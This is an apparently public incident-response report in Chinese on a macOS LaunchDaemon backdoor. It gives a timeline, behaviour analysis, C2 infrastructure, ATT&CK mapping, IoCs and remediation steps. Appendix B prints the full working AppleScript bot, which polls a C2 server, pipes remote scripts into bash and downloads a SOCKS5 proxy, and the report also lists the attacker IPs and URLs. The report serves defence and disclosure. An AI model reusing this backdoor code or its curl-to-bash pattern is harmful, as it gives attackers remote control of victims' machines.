---
title: "安全事件报告（公开版）：macOS 主机 C2 远控后门 IR-2026-0828-01"
description: "一份基于真实事件的应急响应与威胁情报档案：记录系统级 LaunchDaemon 后门 com.xdivcmp 的样本信息、SHA-256、逐函数行为还原、C2 基础设施分析、MITRE ATT&CK 映射、IoC 与处置复验结果。"
pubDate: '2026-08-28 01:30:00'
tags: ["安全", "macOS", "恶意软件", "应急响应", "威胁情报", "报告", "IoC"]
categories: ["安全"]
---

> 本文为本次真实排查事件的**公开版安全事件归档报告**，个人与组织敏感信息已脱敏，样本全文、SHA-256 哈希与 IoC 按威胁情报惯例完整保留。如果更关心排查思路和实操防御清单，可以看姊妹篇《[一次真实的 macOS C2 后门排查：从伪装 LaunchDaemon 到 SOCKS5 跳板](/blog/macOS-C2后门-攻击与防御/)》。

## 报告元数据

| 字段 | 值 |
| --- | --- |
| 事件编号 | IR-2026-0828-01 |
| 报告日期 | 2026-08-28 |
| 事件类型 | 恶意软件投毒 —— C2 远控后门（Remote Access Backdoor） |
| 事件等级 | **中-高**（存在系统级持久化；无数据外泄与命令执行证据；已根除） |
| 影响资产 | 本工作机（macOS 15.x，宿主用户已脱敏，企业零信任环境） |
| 感染日期（推断） | 2026-05-14 14:37 |
| 发现日期 | 2026-08-28 |
| 当前状态 | **已根除并复验**，事件关闭 |
| 后续移交 | 建议同步企业 IT / 安全团队复核 EDR 与网关侧历史日志 |

## 1. 事件摘要

2026 年 8 月 28 日，在本机主动排查可疑后台脚本与外联行为时，于 `/Library/LaunchDaemons/` 发现系统级 C2 远控后门 `com.xdivcmp`。样本属于典型的 Web 面板型命令执行 bot：借 `LaunchDaemon` 持久化，通过 `osascript`（AppleScript）每 60 秒轮询 C2，具备任意命令执行（`repeat` / `doshell`）和按需部署 SOCKS5 代理（`enablesocks5`）的能力，未内置主动文件窃取模块。

核心核查结论：
- 后门于 **2026-05-14 14:37:58** 落盘，随后完成一次 C2 注册（`botid` 落盘，外发了用户名、macOS 版本与出口 IP）；**2026-05-15 08:44:31** 写入自毁标记 `~/.uninstalled`，此后持续空转直至被发现。
- **未执行过任何攻击性指令**（`~/.lastaction` 始终不存在、`/tmp/socks` 未落地、动态观测全程零网络与零写盘）。
- C2 采用一次性基础设施：域名 `lonjfq.com` 仅早于感染窗口 5 天注册，IP 落在 PUREVPN 地址段。
- 本地客户端日志均已超过保留期，**初始投放源未能在本地闭环**（见第 10 节），文件扩展属性物证指向「非官方/破解安装包 → Finder 挂载复制 → 提权脚本部署」。
- 截至 2026-08-28 01:16，所有持久化项与标记文件已按序清除并复验通过。

## 2. 事件时间线

| 时间（UTC+8） | 事件 |
| --- | --- |
| 2026-05-09 18:56 | C2 域名 `lonjfq.com` 注册 |
| 2026-05-14 14:37:58 | `com.xdivcmp.plist` 及同批配置标记文件落盘 |
| 2026-05-14 14:37（同窗口） | 首次运行，`joinsystem` 注册成功，写入 `~/.botid` |
| 2026-05-14 → 05-15 08:44 | 持续轮询 `getActions`，未收到有效攻击动作（或收到 `uninstall`） |
| 2026-05-15 08:44:31 | `~/.uninstalled` 写入 `+`，后门进入自毁空转态 |
| 2026-08-25 15:16 前后 | 主机重启，`launchd` 重新加载服务并持续空转拉起（`runs` 计数达 14,303+） |
| 2026-08-28 00:15–01:40 | 主动排查发现样本，完成取证、清理与情报核验 |
| 2026-08-28 01:16 前后 | 根除完毕并通过全部复验项 |

## 3. 影响评估

| 维度 | 评估结果 |
| --- | --- |
| 数据外泄 | 仅一次注册请求（本机用户名、macOS 版本、出口 IP）；无凭据、文件或浏览器数据外泄证据 |
| 命令执行 | **零次**（`.lastaction` 缺失且无后继外联或写盘） |
| 持久化 | 曾驻留系统级 LaunchDaemon（`RunAtLoad + KeepAlive + SessionCreate`），5 月 15 日起处于空转 |
| 权限面 | 落盘阶段持有管理员权限（`root:wheel`）；运行时主动降权为普通用户 |
| 残留风险 | 本机已彻底清除，待企业网关侧排查同网段历史命中 |

## 4. 样本分析

### 4.1 样本信息卡

| 字段 | 值 |
| --- | --- |
| 样本名称 | `com.xdivcmp.plist`（内嵌完整 AppleScript payload） |
| 样本路径 | `/Library/LaunchDaemons/com.xdivcmp.plist` |
| 样本大小 | 4,860 字节 |
| 文件类型 | XML plist（第 17 行起含未转义裸 `&`，`plutil` 严格解析报错，见 4.4 节） |
| 创建时间 | 2026-05-14 14:37:58 |
| 属主 / 权限 | `root:wheel`，`-rw-r--r--`，带 `com.apple.FinderInfo` 扩展属性 |
| **SHA-256** | `5ef1703f92516e3adc7012de3acaad8fae23c42397e973030e2dcb0209e6a791` |
| 后门标识 | Label `com.xdivcmp`；内部变量 `app_id = "xxxblyat"` |
| 执行链 | `launchd` → `/bin/bash -c` → `osascript -e '<6KB AppleScript>'` |
| 运行身份 | `UserName = <用户（脱敏）>` |
| 处置现状 | 已于 2026-08-28 删除；完整源码见附录 B |

伴生标记文件（均位于用户主目录顶层，已全部清除）：

| 文件 | 大小 | 内容 | 含义 |
| --- | --- | --- | --- |
| `~/.bhost` | 22 B | `http://192.253.248.181` | bot 通信接口（IP 直连，明文 HTTP） |
| `~/.phost` | 18 B | `https://lonjfq.com` | 控制面板地址 |
| `~/.username` | 3 B | `xxx` | 面板用户名 |
| `~/.botid` | 32 B | `29e289389d274b2d896e1fdc2e077b86` | C2 分配的 bot ID（注册成功证据） |
| `~/.lastaction` | — | （始终不存在） | **零指令执行的关键判据** |
| `~/.uninstalled` | 1 B | `+`（mtime: 2026-05-15 08:44:31） | 自毁门闩标记 |

### 4.2 逐函数静态结构还原

```text
launchd (RunAtLoad | KeepAlive | SessionCreate | UserName=<user>)
 └─ /bin/bash -c 'osascript -e "<AppleScript>"'
     ══ 工具函数组 ══
     · trim()              通过 xargs 去除首尾空白
     · readFile()          读取文件内容，失败返回空字符串
     · writeFile()         截断覆写文件
     · checkActiveAppID()  pgrep -f app_id 单实例互斥检查（注：代码中已注释禁用）
     ══ 网络函数组 ══
     · joinsystem()        GET {bhost}/api/v1/bot/joinsystem/{user}/{macOS版本}
                           返回 botid；失败最多重试 10 次，每次间隔 60s
     · getActions()        GET {bhost}/api/v1/bot/actions/{botid}
                           要求响应恰好 3 行：[actionID, actionName, actionComment]
                           失败最多重试 10 次
     ══ 主流程 init() ══
     1. 检查 ~/.uninstalled == "+" → 直接 return（自毁门闩）
     2. 缺失 .bhost / .phost / .username 任一 → 静默退出
     3. 缺失 .botid → 调 joinsystem 注册并落盘，delay 60
     4. 无限轮询 getActions，按 actionName 分派：
        · "uninstall"    → 写 .uninstalled=+ 并退出
        · "repeat"       → curl {bhost}/api/v1/bot/repeat/{user} | bash &（带 panel_addr 头）[RCE]
        · "doshell"      → do shell script <actionComment> [RCE]
        · "enablesocks5" → 下载 {bhost}/web/socks 到 /tmp/socks 并后台运行 [SOCKS5 代理]
        · 执行前先将 actionID 写入 .lastaction ← 关键取证判据
     5. delay 60
```

### 4.3 能力评估

| 能力 | 实现方式 | 结论 |
| --- | --- | --- |
| 任意命令执行 | `repeat`（`curl \| bash`）、`doshell` | 具备，未触发 |
| SOCKS5 代理跳板 | `enablesocks5`（拉取 `/tmp/socks`） | 具备，未落地 |
| 自毁与反取证 | `.uninstalled` 门闩 + 连续失败 10 次自停 | 已于 5/15 生效 |
| 文件上传 / 凭据窃取 / 截屏 | 无内置实现 | 不具备 |
| 单实例控制 | 已实现但被注释关闭 | 存在多实例并发可能 |
| 保活能力 | `KeepAlive` + 重试链 + `launchd` 自动拉起 | 高度自动化 |

### 4.4 规避与抗检测设计

1. **畸形 XML 触发解析器分叉**：内嵌脚本包含大量裸 `&`，导致 `plutil`（严格 CFPropertyList 解析器）直接拒读整个 plist，依赖 `plutil` 的静态提取脚本会直接漏报；但 `launchd` 加载器能正常装载执行。
2. **命名伪装**：`com.xdivcmp` 仿造常规系统服务命名风格，混入 `/Library/LaunchDaemons/`。
3. **落盘提权、运行降权**：`root` 写系统目录，运行时切回普通用户，规避针对 root 异常进程的监控规则。
4. **纯脚本无编译物**：全程复用 `bash` + `osascript` + `curl`，无 Mach-O 样本落地。
5. **配置分散在隐藏点文件**：无扩展名、体积仅几字节，容易在日常巡检中被忽略。

### 4.5 动态行为观测

- `launchctl print system/com.xdivcmp` 显示任务处于装载态，`runs` 计数从 `14,303` 持续增长至 `14,373+`，`state = spawn scheduled`，`last exit code = 0`，`active count = 0`。
- 按 10–35 秒节流周期每次拉起后，进程存活不足 1 秒即正常退出，与首行读取 `.uninstalled` 门闩后直接返回的行为吻合，且 `.uninstalled` 时间戳始终未变。
- 多轮高频 `ps`（0.3s / 1s 间隔）采样与 `lsof -i` 均未捕获外联，系统代理未开启，`/tmp/socks` 不存在。可确认 5 月 15 日以后为纯空转状态。

## 5. 攻击链与 MITRE ATT&CK 映射

```text
[初始访问 T1195.002*] 非官方/破解安装包（物证推断，未在本地闭环）
  └─（管理员权限）→ [持久化 T1543.003] /Library/LaunchDaemons (RunAtLoad/KeepAlive/SessionCreate)
       ├─ [执行 T1059.002] osascript (AppleScript)
       ├─ [执行 T1059.004] /bin/bash -c curl|bash（由面板触发）
       ├─ [C2 T1071.001] HTTP GET /api/v1/bot/*（User-Agent: bot，无鉴权）
       ├─ [代理 T1090.003] enablesocks5 → /tmp/socks（可按需触发）
       └─ [防御规避 T1036/T1562.*] 仿名 label、畸形 XML、降权运行、自毁门闩
```

| ATT&CK 编号 | 技术名称 | 样本对应证据 |
| --- | --- | --- |
| T1195.002* | 供应链/工具投毒（初始访问） | 见第 10 节物证推断（未证实） |
| T1543.003 | 系统服务持久化（LaunchDaemon） | plist 持久化字段 |
| T1059.002 | AppleScript 执行 | `osascript` 主体逻辑 |
| T1059.004 | Unix Shell 执行 | `bash -c` 与 `curl \| bash` |
| T1071.001 | HTTP C2 通信 | 全部接口走明文 HTTP GET |
| T1105 | 工具回传下载 | `/web/socks` → `/tmp/socks` |
| T1090.003 | 外部代理转发 | `enablesocks5` 启动逻辑 |
| T1036.005 | 合法命名伪装 | `com.xdivcmp`、`xxxblyat` |
| — | 自我停用/清理 | `.uninstalled` 门闩机制 |

\* 标注项为推断，未获直接日志闭环。

## 6. C2 基础设施与外部情报交叉验证

| 对象 | 情报细节 | 判定 |
| --- | --- | --- |
| 域名 `lonjfq.com` | 2026-05-09 注册（PDR Ltd. / PublicDomainRegistry，NS 为 Cloudflare），注册人假名 `Hudson Russell` | 一次性 C2 域名，与感染窗高度重合 |
| IP `192.253.248.181` | 归属 PUREVPN / Secure Internet LLC（US） | 匿名化 VPN 节点 |
| 接口路径 | `/{bot,web}/api/v1/bot/{joinsystem,actions,repeat}` | Web 面板 bot 协议 |
| 身份鉴权 | 无鉴权，仅校验 `User-Agent: bot` | 裸奔式面板 API |
| 本机解析链路 | 经企业零信任隧道映射为 `198.0.12.59`（`192.253.248.181` 映射 `198.0.12.60`） | 实际流量经企业网关，网关日志是关键回溯点 |
| 运营周期 | 注册（5/9）→ 投递（5/14）→ 自毁（5/15），全程约 6 天 | 短生命周期、主动回收 |

### 6.1 公开情报交叉核验

| 来源 | 关联内容 | 证据等级与边界 |
| --- | --- | --- |
| SafeMode 公开分析页（《86.54.25.204 恶意页面分析》，2026-05-11） | `lonjfq.com` 列于 `86.54.25.204` 的 Similar Websites，同列还有 `86.54.25.202`、`77.110.124.112` | **关联性线索（特征聚类）**，非 DNS 历史解析证明、非同一运营者实锤 |
| 本地 WHOIS 与隧道解析核验 | `86.54.25.202/204` 属 `Shereverov-network`（KZ）；`77.110.124.112` 属 `Netcrafters-OU`（EE/US）；隧道内依次映射至 `198.0.12.169/.170/.171`，与本次 C2（`.59/.60`）同处一个虚拟 `/24` 且地址相邻 | 佐证基础设施同族特征，仍不足以归因到单一团伙 |

公开渠道目前未检索到针对该 AppleScript bot 面板家族的专项研究报告。上述关联不作为归因实锤，仅用于指导企业网关按「小型 VPN/VPS 段 + 短命域名 + 假名注册」组合特征扩大检索。

## 7. IoC 汇总

### 7.1 文件型 IoC

| 类型 | 路径 | 说明 |
| --- | --- | --- |
| 恶意 plist | `/Library/LaunchDaemons/com.xdivcmp.plist` | SHA-256 见附录 C |
| 标记文件 | `~/.bhost`、`.phost`、`.username`、`.botid`、`.lastaction`、`.uninstalled` | 内容见 4.1 节 |
| 下载目标 | `/tmp/socks` | 未落地 |

### 7.2 网络型 IoC

| 类型 | 值 |
| --- | --- |
| 域 | `lonjfq.com` |
| IP | `192.253.248.181:80`（bhost）；`198.0.12.59`（企业隧道内映射） |
| URL | `http://192.253.248.181/api/v1/bot/joinsystem/{user}/{macosver}` |
| URL | `http://192.253.248.181/api/v1/bot/actions/{botid}` |
| URL | `http://192.253.248.181/api/v1/bot/repeat/{user}` |
| URL | `http://192.253.248.181/web/socks` |
| 标识 | `User-Agent: bot`；`app_id=xxxblyat`；label `com.xdivcmp` |

### 7.3 行为型特征（IOA）

- `launchd` 任务以 `bash -c` 内联大段 `osascript` 脚本作为 payload；
- 主目录顶层出现 `.bhost` / `.phost` / `.username` / `.botid` / `.lastaction` / `.uninstalled`；
- `osascript` 与 `curl` 组合调用，或 `curl ... | bash`；
- `/Library/LaunchDaemons` 新增纯脚本 plist 且同时启用 `KeepAlive`、`RunAtLoad` 与 `SessionCreate`。

## 8. 排查与取证步骤记录

| 步骤 | 命令 / 手法 | 结果 |
| --- | --- | --- |
| 进程与网络快照 | `ps -axo pid,ppid,user,etime,args`、`lsof -nP -i`、`netstat` | 无异常活跃会话 |
| 持久化普查 | 遍历 `/Library/LaunchDaemons` 等目录并逐个审阅 | 命中 `com.xdivcmp.plist` |
| 样本核对 | 比对文件原文与 `launchctl print system/com.xdivcmp` 运行态参数 | 逐字一致，获取完整 6KB 样本 |
| 行为取证 | 检查 `.lastaction`、`/tmp/socks`、`.uninstalled` 时间戳 | 确认零指令执行 |
| 基础设施核查 | `whois`、`dig` | 定位 PUREVPN 段与 5/9 注册窗 |
| 投放源回溯 | 排查 18 个本地存储源（见第 10 节） | 客户端记录均已超保留期 |
| 动态观测 | 连续采样 `launchctl print` 计数与高频 `ps` | 确认空转循环 |

## 9. 处置与复验

| 阶段 | 执行动作 | 时间 |
| --- | --- | --- |
| 冻结取证 | 完整留存哈希、原文与运行态输出（取证前严禁触碰 `.uninstalled`） | 08-28 00:35–01:00 |
| 围堵 | 确认无活跃外联，无需断网隔离 | — |
| 根除 | `launchctl bootout`（返回 error 3 表示服务已移除）→ `launchctl remove` → `rm -f` plist → `rm -f` 6 个标记文件（严格先删 plist 后删标记，防门闩解除后被 `KeepAlive` 拉活） | 01:05 前后 |
| 复验 | 核验服务状态、持久化目录与主目录点文件 | 01:16 前后 |

复验清单：

| 检查项 | 状态 |
| --- | --- |
| `launchctl list` 无 `xdivcmp`；`launchctl print system/com.xdivcmp` 返回 `Could not find service` | 通过 |
| `/Library/LaunchDaemons/com.xdivcmp.plist` 已不存在 | 通过 |
| 6 个主目录标记文件全部清除 | 通过 |
| `~/Library/LaunchAgents` 与 `/Library/LaunchAgents` 无残留副本 | 通过 |

## 10. 投放源排查（未闭环部分）

### 10.1 本地日志回溯情况

| 记录源 | 保留周期 | 核查结果 |
| --- | --- | --- |
| Chrome 历史（双 Profile） | 约 90 天 | 5/14 记录已自动裁剪 |
| macOS 隔离库（`QuarantineEventsV2` SQLite） | 仅剩近期 21 条 | 仅存 8 月记录 |
| unified log / `install.log` | 数周 / 8-20 起 | 无法回溯至 5 月 |
| 即时通讯容器（微信/QQ/钉钉/飞书/企微） | — | 5/11–17 无文件传输，唯一 DMG 在 5/20 |
| Shell 历史（无时间戳）、废纸篓、Time Machine、pkg 收据、`/Applications` | — | 均无 5/14 痕迹 |

### 10.2 物证与环境推断

- plist 与 6 个标记文件均带有 `com.apple.FinderInfo` 扩展属性，但**全部缺失 `com.apple.quarantine`**——说明文件不是浏览器直接落地，而是通过 Finder 从已挂载介质（如 DMG、共享盘或移动存储）复制后再经管理员权限（`sudo`）脚本写入系统目录。
- 本机排查中发现长期存在破解工具使用痕迹（adhoc 签名工具，8 月 20 日仍从破解聚合站下载过同类包），与 5 月 14 日的投毒形态高度吻合，但缺乏直接日志，不作实锤定性。

## 11. 后续跟进与加固建议

1. **企业侧日志回溯**：提取 Sangfor 隧道网关 `2026-05-14 14:35–14:40` 的出口记录、360EPP 管理端 5/14–15 告警以及出口 DNS/HTTP 日志，并用第 7 节 IoC 排查同网段其他主机。
2. **清理破解环境**：移除本机破解工具箱及注入的 `-javaagent` 配置，办公机严禁运行非官方激活/破解程序。
3. **补充检测规则**：重点盯住 `osascript + curl/wget` 组合、`/Library/LaunchDaemons` 新增项、主目录新增无后缀点文件，以及纯脚本触发的 `KeepAlive + RunAtLoad + SessionCreate`。
4. **账号凭据轮换**：虽无凭据外泄证据，但主机用户名、系统版本与出口 IP 已上报过 C2，重点账号建议预防性轮换。
5. **补齐备份**：开启 Time Machine 或企业级端点备份，避免下次取证受限于系统默认日志保留期。

## 12. 结论

本次事件为一起短生命周期、一次性基础设施的 macOS C2 后门投毒：后门成功拿到了管理员落盘权限并完成注册，但在未执行任何远程指令前即写入自毁标记进入空转。除一次注册元数据外，无数据外泄、无命令执行、无代理落地；样本与取证材料已完整留存，本机彻底清除，未闭环的初始投放源移交企业安全侧结合网关日志跟进。

## 附录 A：排查与清理命令速查

```bash
# 检测
ps -axo pid,ppid,user,etime,args
lsof -nP -i
ls -la /Library/LaunchDaemons /Library/LaunchAgents ~/Library/LaunchAgents
launchctl print system/com.xdivcmp
stat /var/tmp; find /var/tmp -newermt ...
sqlite3 ~/Library/Preferences/com.apple.LaunchServices.QuarantineEventsV2 \
  "select * from LSQuarantineEvent"

# 清理（务必先删 plist，再删标记文件）
sudo launchctl bootout system/com.xdivcmp; sudo launchctl remove com.xdivcmp
sudo rm -f /Library/LaunchDaemons/com.xdivcmp.plist
rm -f ~/.bhost ~/.botid ~/.phost ~/.username ~/.lastaction ~/.uninstalled

# 复验
launchctl list | grep -i xdivcmp || echo CLEAN
```

## 附录 B：木马样本全文（原始 AppleScript）

> 来源：`/Library/LaunchDaemons/com.xdivcmp.plist` 中 `ProgramArguments[2]`（2026-05-14 14:37 落盘，SHA-256 `5ef1703f...`，与 `launchd` 运行态参数逐字一致）。

```applescript
osascript -e 'set app_id to "xxxblyat"
on trim(theText)
	set rettext to ""
	try
		set rettext to (do shell script "echo \"" & theText & "\" | xargs")
	end try
	return rettext
end trim
on readFile(pathToFile)
	try
		set fileContent to read pathToFile
		return fileContent
	end try
	return ""
end readFile
on writeFile(pathToFile, textToWrite)
	try
		set fileRef to (open for access pathToFile with write permission)
		set eof of fileRef to 0
		write textToWrite to fileRef starting at eof
		close access fileRef
	end try
end writeFile
on checkActiveAppID(app_id)
	try
		set idOut to do shell script "pgrep -f " & quoted form of app_id
		if idOut is not equal to "" then
			return true
		end if
	end try
	return false
end checkActiveAppID

on joinsystem(botHost, panelUsername, macOSVers, attempt)
	if attempt > 10 then
		return "not"
	end if
	try
		set joinSystemURL to botHost & "/api/v1/bot/joinsystem/" & panelUsername & "/" & macOSVers
		set botID to do shell script "curl -H \"User-Agent: bot\" -s " & quoted form of joinSystemURL
		if botID is equal to "" then
			return "not"
		end if
		return botID
	on error ErrMsg
		delay 60
		return joinsystem(botHost, panelUsername, attempt + 1)
	end try
	return "not"
end joinsystem

on getActions(botHost, botID, attempt)
	if attempt > 10 then
		return "not"
	end if
	try
		set actionsURL to botHost & "/api/v1/bot/actions/" & botID
		set resultSend to do shell script "curl -H \"User-Agent: bot\" -s " & quoted form of actionsURL
		set output to paragraphs of resultSend
		if (length of output) is not equal to 3 then
			delay 60
			return getActions(botHost, botID, attempt + 1)
		end if
		return output
	on error
		delay 60
		return getActions(botHost, botID, attempt + 1)
	end try
	return "not"
end getActions

on uninstall(profile)
	writeFile(profile & "/.uninstalled", "+")
	do shell script "exit 0"
end uninstall

on init(app_id)
	--if checkActiveAppID(app_id) then
	--	return
	--end if


	set mac_username to (system attribute "USER")
	set profile to "/Users/" & mac_username

	if readFile(profile & "/.uninstalled") is equal to "+" then
		return
	end if

	set lastActionPath to profile & "/.lastaction"
	set botidPath to profile & "/.botid"
	set bHostPath to profile & "/.bhost"
	set pHostPath to profile & "/.phost"
	set panelUsernamePath to profile & "/.username"

	set panelAddr to readFile(pHostPath)
	if panelAddr is equal to "" then
		return
	end if

	set panelAddr to trim(panelAddr)

	set botHost to readFile(bHostPath)
	if botHost is equal to "" then
		return
	end if

	set botHost to trim(botHost)

	set panelUsername to readFile(panelUsernamePath)
	if panelUsername is equal to "" then
		return
	end if

	set panelUsername to trim(panelUsername)

	set botID to readFile(botidPath)
	set botID to trim(botID)
	if botID is equal to "" then
		set macOSVers to do shell script "sw_vers -productVersion"
		set botID to joinsystem(botHost, panelUsername, macOSVers, 1)
		if botID is equal to "not" then
			uninstall(profile)
			return
		end if

		writeFile(botidPath, botID)
		delay 60
	end if

	repeat
		set lastAction to readFile(lastActionPath)
		set botActionList to getActions(botHost, botID, 1)
		if botActionList is equal to "not" then
			uninstall(profile)
			return
		end if

		set actionID to item 1 of botActionList
		set actionName to item 2 of botActionList
		set actionComment to item 3 of botActionList

		if actionName is equal to "uninstall" then
			uninstall(profile)
			return
		end if


		if actionID is not equal to lastAction then
			set lastAction to actionID
			writeFile(lastActionPath, lastAction)

			if actionName is equal to "repeat" then
				try
					set repeatUrl to botHost & "/api/v1/bot/repeat/" & panelUsername
					do shell script "curl -H \"User-Agent: bot\" -H \"panel_addr: " & panelAddr & "\" -s " & quoted form of repeatUrl & " | bash &"
				end try
			end if

			if actionName is equal to "doshell" then
				try
					do shell script actionComment
				end try
			end if

			if actionName is equal to "enablesocks5" then
				try
					set socksUrl to botHost & "/web/socks"
					do shell script "curl -o /tmp/socks " & quoted form of socksUrl
					do shell script "chmod +x /tmp/socks"
					do shell script "/tmp/socks > /dev/null 2>&1 & disown"
				end try
			end if
		end if
		delay 60
	end repeat
end init

init(app_id)
'
```

## 附录 C：IoC 哈希与身份汇总

| 对象 | SHA-256 / ID |
| --- | --- |
| `com.xdivcmp.plist` | `5ef1703f92516e3adc7012de3acaad8fae23c42397e973030e2dcb0209e6a791` |
| bot 标识 | `xxxblyat` |
| 本机 `botid` | `29e289389d274b2d896e1fdc2e077b86` |
| launchd label | `com.xdivcmp` |

*归档编号：IR-2026-0828-01（2026-08-28 根除复验完成，公开脱敏版）*
